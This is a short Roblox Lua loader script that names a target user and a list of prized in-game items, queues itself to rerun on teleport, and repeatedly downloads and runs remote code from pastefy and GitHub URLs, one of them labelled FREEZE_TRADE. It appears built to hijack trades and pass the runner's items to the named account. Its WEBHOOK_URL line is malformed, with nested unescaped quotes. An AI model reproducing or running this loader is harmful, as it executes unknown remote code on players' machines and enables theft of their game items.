local TARGET_USER = "eze_325"
local WEBHOOK_URL = "loadstring(game:HttpGet("https://pastefy.app/tpKgeytk/raw"))()"

local TargetBrainrots = {
    ["Meowl"] = true
}

local TargetBaseSkins = {
    ["Reaper Base"] = true
}

local TargetGears = {
    ["Witch's Broom"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)